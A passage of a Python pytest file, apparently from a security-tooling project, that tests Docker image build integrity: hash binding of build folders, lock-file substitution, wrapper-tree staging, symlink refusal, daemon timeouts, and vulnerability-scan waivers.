"""images.ensure on a Docker daemon that stops answering, and the local scan record and waiver it reads."""

import contextlib
import dataclasses
import hashlib
import io
import json
import os
import re
import shutil
import subprocess
import tarfile
import threading
from datetime import UTC, datetime, timedelta
from pathlib import Path

import pytest
import yaml

import dockerargv
import fakebackend
import fdlist
from knight import audit, container, daemons, decision, doctor, guard, images, imagescan, layout, observe, paths, profile, supply, tools

REPO = Path(__file__).resolve().parents[1]
IMAGE_ID = "sha256:" + "a" * 64
OTHER_ID = "sha256:" + "b" * 64


def _box(tmp_path):
    (tmp_path / "containers/box").mkdir(parents=True, exist_ok=True)
    (tmp_path / "containers/box" / "Dockerfile").write_text("FROM scratch\n")


def test_inspecting_an_image_on_a_hung_daemon_is_an_image_error(tmp_path, monkeypatch):
    _box(tmp_path)
    calls = []

    def hung(cmd, **kw):
        calls.append((dockerargv.sub(cmd), kw.get("timeout")))
        if kw.get("timeout") is None:
            # A hung daemon never answers, so a call with no time limit would wait forever.
            raise AssertionError(f"docker {dockerargv.sub(cmd)} has no time limit and would hang")
        raise subprocess.TimeoutExpired(cmd, kw["timeout"])

    monkeypatch.setattr(shutil, "which", lambda n: "/usr/bin/docker")
    monkeypatch.setattr(images.subprocess, "run", hung)
    wanted = images.tag("box", tmp_path)
    # The daemon's timeout, infra_transient as images.image_id raises it, no longer an image error.
    with pytest.raises(daemons.DaemonTimeout, match=rf"^docker image inspect of {wanted} did not finish in {daemons.INSPECT_SECONDS} seconds, so nothing was built; ") as caught:
        images.ensure("box", tmp_path, daemon=daemons.lanes())
    assert isinstance(caught.value.__cause__, subprocess.TimeoutExpired) and not isinstance(caught.value, images.ImageError)
    assert calls == [("image", daemons.INSPECT_SECONDS)]


def test_a_folder_that_moved_since_its_hash_was_bound_is_never_built(tmp_path, monkeypatch):
    _box(tmp_path)
    bound = images.build_ref("box", images.source_sha256("box", tmp_path))
    (tmp_path / "containers/box" / "Dockerfile").write_text("FROM scratch\nLABEL edited=1\n")
    monkeypatch.setattr(images.subprocess, "run", lambda cmd, **kw: pytest.fail(f"docker {dockerargv.sub(cmd)} ran for a moved folder"))
    with pytest.raises(images.SourceMoved, match=r"^build folder box changed after the call's exec_sha256 was taken: it hashes to [0-9a-f]{12} now"):
        images.ready("box", tmp_path, daemon=daemons.lanes(), bound=bound)
    with pytest.raises(images.SourceMoved):
        images.ensure("box", tmp_path, daemon=daemons.lanes(), bound=bound)


def _tree(path):
    return {str(f.relative_to(path)): f.read_bytes() for f in sorted(path.rglob("*")) if f.is_file()}


@pytest.mark.parametrize("edit_at", ["inspect", "build"])
def test_docker_builds_exactly_the_bytes_the_bound_hash_covers(tmp_path, monkeypatch, edit_at):
    # The operator saves a Dockerfile edit after the bound check: while Knight asks the daemon for the image, or while
    # Docker reads the build context. The image under the old tag and label is never built from the edited bytes.
    _box(tmp_path)
    original = _tree(tmp_path / "containers/box")
    full = images.source_sha256("box", tmp_path)
    builds = []

    def edit():
        (tmp_path / "containers/box" / "Dockerfile").write_text("FROM scratch\nLABEL planted=1\n")

    def fake(cmd, **kw):
        args = dockerargv.args(cmd)
        if args[:2] == ["image", "ls"]:
            return subprocess.CompletedProcess(cmd, 0, "", "")  # the tag is not there (images._labelled asks)
        if args[:2] == ["image", "inspect"]:
            if edit_at == "inspect":
                edit()
            return subprocess.CompletedProcess(cmd, 1, "", "Error: No such image\n")
        if args[0] == "build":
            if edit_at == "build":
                edit()
            # What Docker reads from the context it was given, and the label it puts on the image.
            builds.append((_tree(Path(args[-1])), args[args.index("--label") + 1]))
            return subprocess.CompletedProcess(cmd, 0, "sha256:" + "c" * 64 + "\n", "")
        raise AssertionError(f"unexpected docker {args}")

    monkeypatch.setattr(shutil, "which", lambda n: "/usr/bin/docker")
    monkeypatch.setattr(images.subprocess, "run", fake)
    bound = images.build_ref("box", full)
    if edit_at == "inspect":
        with pytest.raises(images.SourceMoved, match=rf"^build folder box changed after its hash was taken: the copy Knight builds from hashes to [0-9a-f]{{12}}, not {full[:12]}"):
            images.ready("box", tmp_path, daemon=daemons.lanes(), bound=bound)
        assert builds == []
    else:
        assert images.ready("box", tmp_path, daemon=daemons.lanes(), bound=bound) == f"knight-box:{full[:16]}"
        assert builds == [(original, f"knight.src={full}")]


def test_the_guard_passes_a_moved_folder_through_as_itself(monkeypatch):
    # run.py refuses a moved folder as policy, and any other guard build failure as Knight's own, so the guard keeps the class.
    monkeypatch.setattr(images, "ensure", lambda *a, **k: (_ for _ in ()).throw(images.SourceMoved("moved")))
    with pytest.raises(images.SourceMoved, match="^moved$"):
        guard.ensure_image(daemon=daemons.lanes(), bound="build:guard@" + "0" * 64)


def _folder_with(root, files):
    (root / "containers/box").mkdir(parents=True)
    (root / "containers/box" / "Dockerfile").write_bytes(b"FROM scratch\n")
    for rel, body in files.items():
        (root / "containers/box" / rel).write_bytes(body)
    return root / "containers/box"


def test_two_folders_whose_old_concatenations_match_hash_apart(tmp_path):
    # The old hash took each file as path, NUL, content, NUL with no lengths, so a file whose content holds NUL bytes
    # could carry what reads as the next file's path and content. A swapped folder built that way kept the tag, the
    # label and the build ref of the folder a call was bound to.
    one = _folder_with(tmp_path / "one", {"a": b"x\0b\0y"})
    two = _folder_with(tmp_path / "two", {"a": b"x", "b": b"y"})

    def old(path):
        return b"".join(str(f.relative_to(path)).encode() + b"\0" + f.read_bytes() + b"\0" for f in sorted(path.rglob("*")) if f.is_file())

    assert _tree(one) != _tree(two)
    assert old(one) == old(two)
    assert images.source_sha256("box", tmp_path / "one") != images.source_sha256("box", tmp_path / "two")


def test_the_folder_hash_of_a_fixed_folder_is_pinned(tmp_path):
    # A change to how the folder is encoded renames every image Knight builds and moves every bound exec_sha256.
    _folder_with(tmp_path, {"run.sh": b"#!/bin/sh\necho ok\n"})
    assert images.source_sha256("box", tmp_path) == "6434151301ae1181d6571cb6314ab4ddc295229b0895ddf8e10e15baaf6e37d2"


# --- a lock given in place of the folder's tool.lock (GA-305a: a machine lock row, supply.effective_lock) -------------

COMMITTED = b'{"tool":"box","version":"1"}'
MACHINE = b'{"tool":"box","version":"2"}'


def test_a_given_lock_replaces_the_committed_one_in_the_hash(tmp_path):
    _folder_with(tmp_path / "given", {"run.sh": b"#!/bin/sh\necho ok\n", "tool.lock": COMMITTED})
    # The folder as it would be with the machine lock's bytes written into its tool.lock.
    _folder_with(tmp_path / "written", {"run.sh": b"#!/bin/sh\necho ok\n", "tool.lock": MACHINE})
    committed = images.source_sha256("box", tmp_path / "given")
    given = images.source_sha256("box", tmp_path / "given", lock=MACHINE)
    assert given == images.source_sha256("box", tmp_path / "written")
    assert given != committed
    # The committed file is read, never written.
    assert (tmp_path / "given" / "containers/box" / "tool.lock").read_bytes() == COMMITTED
    # A lock given for a folder that carries none is refused: only a locked folder takes a machine lock.
    _folder_with(tmp_path / "bare", {"run.sh": b"#!/bin/sh\necho ok\n"})
    with pytest.raises(images.ImageError, match=r"^build folder box has no tool\.lock, so no lock can replace it"):
        images.source_sha256("box", tmp_path / "bare", lock=MACHINE)
    # Only the folder's own tool.lock is replaced, never a file of that name further down.
    _folder_with(tmp_path / "deep", {"run.sh": b"#!/bin/sh\necho ok\n", "tool.lock": COMMITTED})
    (tmp_path / "deep" / "containers/box" / "sub").mkdir()
    (tmp_path / "deep" / "containers/box" / "sub" / "tool.lock").write_bytes(COMMITTED)
    shutil.copytree(tmp_path / "deep", tmp_path / "deep-written")
    (tmp_path / "deep-written" / "containers/box" / "tool.lock").write_bytes(MACHINE)
    assert images.source_sha256("box", tmp_path / "deep", lock=MACHINE) == images.source_sha256("box", tmp_path / "deep-written")


def test_with_no_lock_given_the_hash_is_unchanged(tmp_path):
    _folder_with(tmp_path, {"run.sh": b"#!/bin/sh\necho ok\n"})
    assert images.source_sha256("box", tmp_path, lock=None) == "6434151301ae1181d6571cb6314ab4ddc295229b0895ddf8e10e15baaf6e37d2"
    (tmp_path / "containers/box" / "tool.lock").write_bytes(COMMITTED)
    full = images.source_sha256("box", tmp_path)
    assert images.source_sha256("box", tmp_path, lock=None) == full
    # The committed bytes given as the lock hash as the folder does.
    assert images.source_sha256("box", tmp_path, lock=COMMITTED) == full
    # Every folder in the checkout hashes as it did, the in-house ones and the locked ones alike.
    for name in layout.holding(REPO):
        assert images.source_sha256(name, lock=None) == images.source_sha256(name), name


@pytest.mark.parametrize("edit_at", ["none", "copy"])
def test_the_private_build_copy_holds_the_given_lock_and_hashes_to_the_bound_value(tmp_path, monkeypatch, edit_at):
    _folder_with(tmp_path, {"run.sh": b"#!/bin/sh\necho ok\n", "tool.lock": COMMITTED})
    full = images.source_sha256("box", tmp_path, lock=MACHINE)
    bound = images.build_ref("box", full)
    builds = []
    copytree = shutil.copytree

    def edited(src, dst, **kw):
        # Anything else in the folder saved after the hash was taken, just before the copy is made, still refuses.
        (tmp_path / "containers/box" / "run.sh").write_bytes(b"#!/bin/sh\necho planted\n")
        return copytree(src, dst, **kw)

    def fake(cmd, **kw):
        args = dockerargv.args(cmd)
        if args[:2] == ["image", "ls"]:
            return subprocess.CompletedProcess(cmd, 0, "", "")  # the tag is not there (images._labelled asks)
        if args[:2] == ["image", "inspect"]:
            return subprocess.CompletedProcess(cmd, 1, "", "Error: No such image\n")
        if args[0] == "build":
            builds.append((_tree(Path(args[-1])), args[args.index("--label") + 1]))
            return subprocess.CompletedProcess(cmd, 0, "sha256:" + "c" * 64 + "\n", "")
        raise AssertionError(f"unexpected docker {args}")

    monkeypatch.setattr(shutil, "which", lambda n: "/usr/bin/docker")
    monkeypatch.setattr(images.subprocess, "run", fake)
    if edit_at == "copy":
        monkeypatch.setattr(images.shutil, "copytree", edited)
        with pytest.raises(images.SourceMoved, match=rf"^build folder box changed after its hash was taken: the copy Knight builds from hashes to [0-9a-f]{{12}}, not {full[:12]}"):
            images.ready("box", tmp_path, daemon=daemons.lanes(), bound=bound, lock=MACHINE, installing=True)
        assert builds == []
        return
    # A folder with a tool.lock is built only by knight tools install, which readies it with `installing`.
    assert images.ready("box", tmp_path, daemon=daemons.lanes(), bound=bound, lock=MACHINE, installing=True) == f"knight-box:{full[:16]}"
    [(context, label)] = builds
    assert context["tool.lock"] == MACHINE
    assert label == f"knight.src={full}"
    # The folder in the checkout keeps its committed lock.
    assert (tmp_path / "containers/box" / "tool.lock").read_bytes() == COMMITTED
    # Bound to the committed lock's hash, a build with the machine lock refuses before Docker is asked anything.
    monkeypatch.setattr(images.subprocess, "run", lambda cmd, **kw: pytest.fail(f"docker {dockerargv.sub(cmd)} ran for a moved lock"))
    with pytest.raises(images.SourceMoved, match=r"^build folder box changed after the call's exec_sha256 was taken"):
        images.ready("box", tmp_path, daemon=daemons.lanes(), bound=images.build_ref("box", images.source_sha256("box", tmp_path)), lock=MACHINE)


# --- the in-image wrapper tree, hashed into and staged in the folders that carry it (images.WRAPPED) ---------------

WRAPPER_FILES = {
    "go.mod": b"module knight/wrapper\n\ngo 1.27\n",
    "main.go": b"package main\n\nfunc main() {}\n",
    "control/control.go": b"package control\n",
}


def _wrapped_repo(root, folder="nmap", files=None):
    """A checkout holding build folder `folder`, whose Dockerfile copies the wrapper tree, and that tree beside it."""
    (layout.folder(folder, root)).mkdir(parents=True)
    (layout.folder(folder, root) / "Dockerfile").write_bytes(b"FROM scratch\nCOPY wrapper/ /src/\n")
    for rel, body in (files or {}).items():
        (layout.folder(folder, root) / rel).write_bytes(body)
    for rel, body in WRAPPER_FILES.items():
        (root / "sandbox/wrapper" / rel).parent.mkdir(parents=True, exist_ok=True)
        (root / "sandbox/wrapper" / rel).write_bytes(body)
    return layout.folder(folder, root)


def _hash_before_the_wrapper(path):
    """The folder hash as images.py took it before the wrapper joined it: the folder's own files, nothing beside it."""
    digest = hashlib.sha256(b"knight-tree/2\n")
    for f in sorted(path.rglob("*")):
        if f.is_file():
            rel, content = str(f.relative_to(path)).encode(), f.read_bytes()
            digest.update(len(rel).to_bytes(8, "big") + rel + len(content).to_bytes(8, "big") + content)
    return digest.hexdigest()


@pytest.mark.parametrize("folder", ["directory-paths", "kubescape", "nmap", "naabu", "tshark", "zeek"])
def test_a_wrapper_change_changes_the_tag_of_an_opted_in_folder(tmp_path, folder):
    # zap-active joined for ZAP's API scan; test_zap_active_hashes_with_zaps_harden_py_staged
    # holds it to both the wrapper tree and its staged harden.py. re-identify joined to be handed its binary;
    # test_re_identify_is_wrapped_and_its_entrypoint_stays_the_tool holds its Dockerfile. ghidra
    # joined the same way; tests/test_ghidra_folder.py holds its Dockerfile. rea joined with its
    # profile; tests/test_rea_folder.py holds its Dockerfile to ghidra's.
    assert set(images.WRAPPED) == {"nmap", "naabu", "zap-active", "re-identify", "ghidra", "directory-paths", "tshark", "zeek", "rea", "kubescape"}
    _wrapped_repo(tmp_path, folder)
    before, tag = images.source_sha256(folder, tmp_path), images.tag(folder, tmp_path)
    # The wrapper's files hash as paths under wrapper/ in the folder's own encoding: the bytes of a folder that held
    # the tree itself, so the build copy that holds it hashes to the same value.
    flat = tmp_path / "flat"
    shutil.copytree(layout.folder(folder, tmp_path), flat / "containers/box")
    shutil.copytree(tmp_path / "sandbox/wrapper", flat / "containers/box" / "wrapper")
    assert before == images.source_sha256("box", flat)
    assert before != _hash_before_the_wrapper(layout.folder(folder, tmp_path))
    for edit in ("main.go", "control/control.go", "control/new.go"):
        (tmp_path / "sandbox/wrapper" / edit).write_bytes(b"package control\n// edited\n")
        moved = images.source_sha256(folder, tmp_path)
        assert moved != before, edit
        assert images.tag(folder, tmp_path) != tag, edit
        before = moved
    # The repository's own folders carry the repository's own wrapper tree.
    for name in images.WRAPPED:
        assert images.source_sha256(name) != _hash_before_the_wrapper(layout.folder(name, REPO)), name


def test_a_folder_that_does_not_opt_in_hashes_as_before(tmp_path):
    _wrapped_repo(tmp_path)
    _folder_with(tmp_path, {"run.sh": b"#!/bin/sh\necho ok\n"})
    # A wrapper tree beside a folder that does not opt in leaves its hash as it was.
    assert images.source_sha256("box", tmp_path) == "6434151301ae1181d6571cb6314ab4ddc295229b0895ddf8e10e15baaf6e37d2"
    others = [name for name in layout.holding(REPO) if name not in images.WRAPPED and name not in images.STAGED]
    assert set(others) >= {"guard", "osint", "replay", "zap", "crawler"}
    for name in others:
        assert images.source_sha256(name) == _hash_before_the_wrapper(layout.folder(name, REPO)), name
    # Nor is the tree staged into such a folder's build copy.
    copy = tmp_path / "copy"
    copy.mkdir()
    images.stage_wrapper("box", tmp_path, copy)
    assert list(copy.iterdir()) == []


def _capturing_build(monkeypatch, builds):
    def fake(cmd, **kw):
        args = dockerargv.args(cmd)
        if args[:2] == ["image", "ls"]:
            return subprocess.CompletedProcess(cmd, 0, "", "")  # the tag is not there (images._labelled asks)
        if args[:2] == ["image", "inspect"]:
            return subprocess.CompletedProcess(cmd, 1, "", "Error: No such image\n")
        if args[0] == "build":
            builds.append((_tree(Path(args[-1])), args[args.index("--label") + 1]))
            return subprocess.CompletedProcess(cmd, 0, "sha256:" + "c" * 64 + "\n", "")
        raise AssertionError(f"unexpected docker {args}")

    monkeypatch.setattr(shutil, "which", lambda n: "/usr/bin/docker")
    monkeypatch.setattr(images.subprocess, "run", fake)


def test_the_build_copy_holds_the_wrapper_and_hashes_to_the_bound_value(tmp_path, monkeypatch):
    _wrapped_repo(tmp_path, files={"tool.lock": COMMITTED})
    full = images.source_sha256("nmap", tmp_path, lock=MACHINE)
    builds = []
    _capturing_build(monkeypatch, builds)
    got = images.ready("nmap", tmp_path, daemon=daemons.lanes(), bound=images.build_ref("nmap", full), lock=MACHINE, installing=True)
    assert got == f"knight-nmap:{full[:16]}"
    [(context, label)] = builds
    # One copy holds the folder, the machine lock and the wrapper tree at the path the Dockerfile copies.
    assert {rel: body for rel, body in context.items() if rel.startswith("wrapper/")} == {f"wrapper/{rel}": body for rel, body in WRAPPER_FILES.items()}
    assert context["tool.lock"] == MACHINE
    assert context["Dockerfile"] == b"FROM scratch\nCOPY wrapper/ /src/\n"
    assert label == f"knight.src={full}"
    # The checkout is read, never written.
    assert not (tmp_path / "containers/nmap" / "wrapper").exists()
    assert (tmp_path / "containers/nmap" / "tool.lock").read_bytes() == COMMITTED


@pytest.mark.parametrize("edit_at", ["bound", "copy"])
def test_a_wrapper_file_edited_after_the_hash_refuses_with_sourcemoved(tmp_path, monkeypatch, edit_at):
    _wrapped_repo(tmp_path, files={"tool.lock": COMMITTED})
    full = images.source_sha256("nmap", tmp_path)
    bound = images.build_ref("nmap", full)
    builds = []
    _capturing_build(monkeypatch, builds)

    def edit():
        (tmp_path / "sandbox/wrapper" / "main.go").write_bytes(b"package main\n\nfunc main() { planted() }\n")

    if edit_at == "bound":
        # Saved after the call's exec_sha256 was taken: refused before Docker is asked anything.
        edit()
        monkeypatch.setattr(images.subprocess, "run", lambda cmd, **kw: pytest.fail(f"docker {dockerargv.sub(cmd)} ran for a moved wrapper"))
        with pytest.raises(images.SourceMoved, match=r"^build folder nmap changed after the call's exec_sha256 was taken"):
            images.ready("nmap", tmp_path, daemon=daemons.lanes(), bound=bound, installing=True)
        return
    copytree = shutil.copytree

    def edited(src, dst, *args, **kw):
        # Saved after the hash was checked, while the private copy is made: the copy's one re-hash covers the wrapper.
        if Path(src) == tmp_path / "sandbox/wrapper":
            edit()
        return copytree(src, dst, *args, **kw)

    monkeypatch.setattr(images.shutil, "copytree", edited)
    with pytest.raises(images.SourceMoved, match=rf"^build folder nmap changed after its hash was taken: the copy Knight builds from hashes to [0-9a-f]{{12}}, not {full[:12]}"):
        images.ready("nmap", tmp_path, daemon=daemons.lanes(), bound=bound, installing=True)
    assert builds == []


def _naabu_checkout(root):
    """A checkout holding the repository's naabu folder, its trust table and the wrapper tree, for supply.stage."""
    for name in ("containers/naabu", "sandbox/wrapper", "config/supply"):
        shutil.copytree(REPO / name, root / name)
    return supply.canonical_lock_bytes(supply.read_lock("naabu", root))


@pytest.mark.parametrize("where", ["file", "folder", "tree"])
def test_a_symbolic_link_in_the_wrapper_tree_is_refused(tmp_path, monkeypatch, where):
    repo = tmp_path / "repo"
    lock = _naabu_checkout(repo)
    if where == "file":
        (repo / "sandbox/wrapper" / "control" / "link.go").symlink_to(repo / "sandbox/wrapper" / "main.go")
        said = r"holds a symbolic link, wrapper/control/link\.go"
    elif where == "folder":
        (repo / "sandbox/wrapper" / "linked").symlink_to(tmp_path)
        said = r"holds a symbolic link, wrapper/linked"
    else:
        shutil.move(repo / "sandbox/wrapper", tmp_path / "elsewhere")
        (repo / "sandbox/wrapper").symlink_to(tmp_path / "elsewhere")
        said = r"the wrapper tree sandbox/wrapper/ is a symbolic link"
    # The hash refuses it, so no exec_sha256 or tag is taken over it.
    with pytest.raises(images.ImageError, match=said):
        images.source_sha256("naabu", repo)
    # The shared helper refuses it whichever caller stages it, and leaves no wrapper copy behind.
    copy = tmp_path / "copy"
    copy.mkdir()
    with pytest.raises(images.ImageError, match=said):
        images.stage_wrapper("naabu", repo, copy)
    assert list(copy.iterdir()) == []
    # _build, through ready: nothing reaches Docker.
    monkeypatch.setattr(images.subprocess, "run", lambda cmd, **kw: pytest.fail(f"docker {dockerargv.sub(cmd)} ran over a linked wrapper"))
    with pytest.raises(images.ImageError, match=said):
        images.ready("naabu", repo, daemon=daemons.lanes(), lock=lock, installing=True)
    # supply.stage, for the daily scan: refused as a FetchError, and no half-built context is left.
    work = tmp_path / "work"
    work.mkdir()
    with pytest.raises(supply.FetchError, match=said):
        supply.stage("naabu", lock, work, root=repo)
    assert list(work.iterdir()) == []


def test_a_folder_that_holds_its_own_wrapper_folder_is_refused(tmp_path):
    _wrapped_repo(tmp_path)
    (tmp_path / "containers/nmap" / "wrapper").mkdir()
    (tmp_path / "containers/nmap" / "wrapper" / "main.go").write_bytes(b"package main\n")
    with pytest.raises(images.ImageError, match=r"^build folder nmap holds its own wrapper/"):
        images.source_sha256("nmap", tmp_path)
    copy = tmp_path / "copy"
    shutil.copytree(tmp_path / "containers/nmap", copy)
    with pytest.raises(images.ImageError, match=r"^build folder nmap holds its own wrapper/"):
        images.stage_wrapper("nmap", tmp_path, copy)
    # What was there is left as it was.
    assert (copy / "wrapper" / "main.go").read_bytes() == b"package main\n"


def _zap_repo(root):
    """A checkout holding containers/zap/ with its harden.py, containers/zap-active/, whose Dockerfile copies a harden.py it does not hold, and
    the wrapper tree zap-active carries (images.WRAPPED)."""
    for rel, body in WRAPPER_FILES.items():
        (root / "sandbox/wrapper" / rel).parent.mkdir(parents=True, exist_ok=True)
        (root / "sandbox/wrapper" / rel).write_bytes(body)
    (root / "containers/zap").mkdir(parents=True)
    (root / "containers/zap" / "Dockerfile").write_bytes(b"FROM scratch\nCOPY harden.py /opt/knight/\n")
    (root / "containers/zap" / "harden.py").write_bytes(b"ADDONS = {}\n")
    (root / "containers/zap-active").mkdir(parents=True)
    (root / "containers/zap-active" / "Dockerfile").write_bytes(b"FROM scratch\nCOPY active.py harden.py /opt/knight/\n")
    (root / "containers/zap-active" / "active.py").write_bytes(b"POLICIES = {}\n")
    return root / "containers/zap-active"


def test_zap_active_hashes_with_zaps_harden_py_staged(tmp_path, monkeypatch):
    # containers/stealth/ takes browse.py the same way.
    assert images.STAGED == {"zap-active": (("harden.py", "zap"),),
                             "stealth": (("browse.py", "browser"),)}
    _zap_repo(tmp_path)
    full = images.source_sha256("zap-active", tmp_path)
    # zap's harden.py hashes as the file harden.py in the folder's own encoding: the bytes of a folder that held it.
    flat = tmp_path / "flat"
    shutil.copytree(tmp_path / "containers/zap-active", flat / "containers/box")
    shutil.copy(tmp_path / "containers/zap" / "harden.py", flat / "containers/box" / "harden.py")
    shutil.copytree(tmp_path / "sandbox/wrapper", flat / "containers/box" / "wrapper")
    assert full == images.source_sha256("box", flat) != _hash_before_the_wrapper(tmp_path / "containers/zap-active")
    # zap-active carries the in-image wrapper too, so a wrapper edit moves its tag and leaves zap's as it was.
    zap = images.source_sha256("zap", tmp_path)
    (tmp_path / "sandbox/wrapper" / "main.go").write_bytes(b"package main\n// edited\n")
    assert images.source_sha256("zap-active", tmp_path) != full and images.source_sha256("zap", tmp_path) == zap
    (tmp_path / "sandbox/wrapper" / "main.go").write_bytes(WRAPPER_FILES["main.go"])
    # An edit to harden.py moves both folders' tags, the baseline image's and the active image's.
    zap, tag = images.source_sha256("zap", tmp_path), images.tag("zap-active", tmp_path)
    (tmp_path / "containers/zap" / "harden.py").write_bytes(b"ADDONS = {'x': 'y'}\n")
    assert images.source_sha256("zap-active", tmp_path) != full and images.tag("zap-active", tmp_path) != tag
    assert images.source_sha256("zap", tmp_path) != zap
    full = images.source_sha256("zap-active", tmp_path)
    # The build copy holds it at the path the Dockerfile copies, and hashes to the bound value; the checkout is not written.
    builds = []
    _capturing_build(monkeypatch, builds)
    got = images.ready("zap-active", tmp_path, daemon=daemons.lanes(), bound=images.build_ref("zap-active", full))
    assert got == f"knight-zap-active:{full[:16]}"
    [(context, label)] = builds
    assert context == {"Dockerfile": b"FROM scratch\nCOPY active.py harden.py /opt/knight/\n", "active.py": b"POLICIES = {}\n",
                       "harden.py": b"ADDONS = {'x': 'y'}\n", **{f"wrapper/{rel}": body for rel, body in WRAPPER_FILES.items()}}
    assert label == f"knight.src={full}"
    assert sorted(p.name for p in (tmp_path / "containers/zap-active").iterdir()) == ["Dockerfile", "active.py"]
    # The shared helper stages it whichever caller builds, and stages nothing into a folder that does not take it.
    copy = tmp_path / "copy"
    shutil.copytree(tmp_path / "containers/zap-active", copy)
    images.stage_wrapper("zap-active", tmp_path, copy)
    assert (copy / "harden.py").read_bytes() == b"ADDONS = {'x': 'y'}\n"
    assert {str(f.relative_to(copy / "wrapper")): f.read_bytes() for f in (copy / "wrapper").rglob("*") if f.is_file()} == WRAPPER_FILES
    assert images.stages("zap-active") and images.stages("nmap") and not images.stages("zap") and not images.stages("lab/counter")


def test_zap_active_refuses_a_harden_py_of_its_own_or_a_linked_one(tmp_path):
    _zap_repo(tmp_path)
    (tmp_path / "containers/zap-active" / "harden.py").write_bytes(b"ADDONS = {'planted': 'x'}\n")
    with pytest.raises(images.ImageError, match=r"^build folder zap-active holds its own harden\.py, where containers/zap/harden\.py is staged"):
        images.source_sha256("zap-active", tmp_path)
    copy = tmp_path / "copy"
    shutil.copytree(tmp_path / "containers/zap-active", copy)
    with pytest.raises(images.ImageError, match=r"^build folder zap-active holds its own harden\.py"):
        images.stage_wrapper("zap-active", tmp_path, copy)
    assert (copy / "harden.py").read_bytes() == b"ADDONS = {'planted': 'x'}\n"
    (tmp_path / "containers/zap-active" / "harden.py").unlink()
    (tmp_path / "containers/zap" / "harden.py").unlink()
    (tmp_path / "containers/zap" / "harden.py").symlink_to(tmp_path / "containers/zap" / "Dockerfile")
    with pytest.raises(images.ImageError, match=r"containers/zap/harden\.py is a symbolic link"):
        images.source_sha256("zap-active", tmp_path)
    (tmp_path / "containers/zap" / "harden.py").unlink()
    with pytest.raises(images.ImageError, match=r"containers/zap/harden\.py is missing"):
        images.source_sha256("zap-active", tmp_path)


def test_an_opted_in_folder_with_no_wrapper_tree_is_refused(tmp_path):
    _folder_with(tmp_path, {})
    shutil.move(tmp_path / "containers/box", tmp_path / "containers/nmap")
    with pytest.raises(images.ImageError, match=r"^build folder nmap carries the in-image wrapper, and the repository has no sandbox/wrapper/ folder"):
        images.source_sha256("nmap", tmp_path)


# --- the local scan record and the waiver ---------------------------------------------------------------


def _built(tmp_path, monkeypatch, image_id=IMAGE_ID):
    """A daemon that already holds the box image under its full hash, with `image_id` as its id; nothing builds.
    With `image_id` None the daemon answers that it has no such image when asked for its id."""
    _box(tmp_path)
    full = images.source_sha256("box", tmp_path)
    seen = []

    def fake(cmd, **kw):
        args = dockerargv.args(cmd)
        seen.append(args)
        assert kw.get("timeout"), f"docker {args} has no time limit"
        if args[:2] == ["image", "ls"]:
            return subprocess.CompletedProcess(cmd, 0, "", "")  # the tag is not there (images._labelled asks)
        if args[:2] == ["image", "inspect"] and args[3] == "{{.Id}}":
            if image_id is None:
                return subprocess.CompletedProcess(cmd, 1, "", "Error: No such image\n")
            return subprocess.CompletedProcess(cmd, 0, image_id + "\n", "")
        if args[:2] == ["image", "inspect"]:
            return subprocess.CompletedProcess(cmd, 0, full + "\n", "")
        raise AssertionError(f"unexpected docker {args}")

    monkeypatch.setattr(shutil, "which", lambda n: "/usr/bin/docker")
    monkeypatch.setattr(images.subprocess, "run", fake)
    return seen


def _home():
    return Path(os.environ["KNIGHT_HOME"])


def _finding(vid, severity):
    return {"id": vid, "severity": severity, "url": f"https://nvd.nist.gov/vuln/detail/{vid}", "packages": ["openssl 3.5.4-r0"]}


def _record(image_id=IMAGE_ID, findings=None, scanned="2026-10-25T08:00:00+00:00", db_built=None, image="knight-box:x", source=None):
    """A scan record on disk; its database was built when it was scanned unless `db_built` names another time, and
    `db_built=False` leaves the field out; with `source` it carries that folder hash, as knight tools scan writes it now."""
    path = _home() / "freshness" / f"{image_id.removeprefix('sha256:')}.json"
    path.parent.mkdir(parents=True, exist_ok=True)
    found = [_finding("CVE-2026-1", "Critical"), _finding("CVE-2026-2", "High")] if findings is None else findings
    body = {"image_id": image_id, "image": image, "scanned": scanned, "grype_version": imagescan.GRYPE_VERSION,
            "db_built": scanned if db_built is None else db_built, "findings": found}
    if db_built is False:
        del body["db_built"]
    if source is not None:
        body["source_sha256"] = source
    path.write_text(json.dumps(body))
    return path


def _waiver(image_id=IMAGE_ID, expires=None, reason="the fixed base is not released yet; tracked in issue 67"):
    path = _home() / "waivers" / f"{IMAGE_ID.removeprefix('sha256:')}.json"
    path.parent.mkdir(parents=True, exist_ok=True)
    body = {"image_id": image_id, "expires": expires or (datetime.now(UTC) + timedelta(days=7)).isoformat(), "reason": reason}
    path.write_text(json.dumps(body))
    return path


def test_a_flagged_image_is_refused_with_the_finding_count(tmp_path, monkeypatch):
    _built(tmp_path, monkeypatch)
    _record()
    wanted = images.tag("box", tmp_path)
    with pytest.raises(images.ImageError) as caught:
        images.ensure("box", tmp_path, daemon=daemons.lanes(), engagement="eng-scan")
    said = str(caught.value)
    assert said.startswith(f"{wanted} ({IMAGE_ID[:19]}) is refused: its scan of 2026-10-25T08:00:00+00:00 lists 2 fixable Critical or High findings (CVE-2026-1, CVE-2026-2)")
    assert "no waiver" in said and "docs/tool-freshness.md" in said
    assert not audit.chain_path("eng-scan").exists()


def test_a_flagged_image_does_not_stop_tools_build(tmp_path, monkeypatch):
    # Building is how a flagged image gets replaced, so the refusal belongs to the call path alone.
    _built(tmp_path, monkeypatch)
    _record()
    monkeypatch.setattr(tools, "folders", lambda root=None: ["box"])
    assert tools.build(tmp_path, daemon=daemons.lanes()) == [("box", images.tag("box", tmp_path))]


def test_a_dated_waiver_bound_to_the_image_id_lets_it_run_and_is_recorded(tmp_path, monkeypatch):
    _built(tmp_path, monkeypatch)
    _record()
    waiver = _waiver()
    wanted = images.tag("box", tmp_path)
    assert images.ensure("box", tmp_path, daemon=daemons.lanes(), engagement="eng-scan") == wanted
    [entry] = [e for e in audit.read("eng-scan") if e["kind"] == images.WAIVER]
    w = json.loads(waiver.read_text())
    assert entry["data"] == {"image": wanted, "image_id": IMAGE_ID, "findings": 2, "scanned": "2026-10-25T08:00:00+00:00",
                             "expires": w["expires"], "reason": w["reason"], "waiver_sha256": hashlib.sha256(waiver.read_bytes()).hexdigest()}
    # A waiver is spent at image time, while a planned call is checked, so it changes no fact a plan was made from.
    assert images.WAIVER in decision.NO_FACT


def _repo_built(monkeypatch, *names):
    """A daemon that already holds the images of these repository folders, each with IMAGE_ID as its id."""
    full = {images.tag(n): images.source_sha256(n) for n in names}

    def fake(cmd, **kw):
        args = dockerargv.args(cmd)
        assert kw.get("timeout"), f"docker {args} has no time limit"
        if args[:2] == ["image", "ls"]:
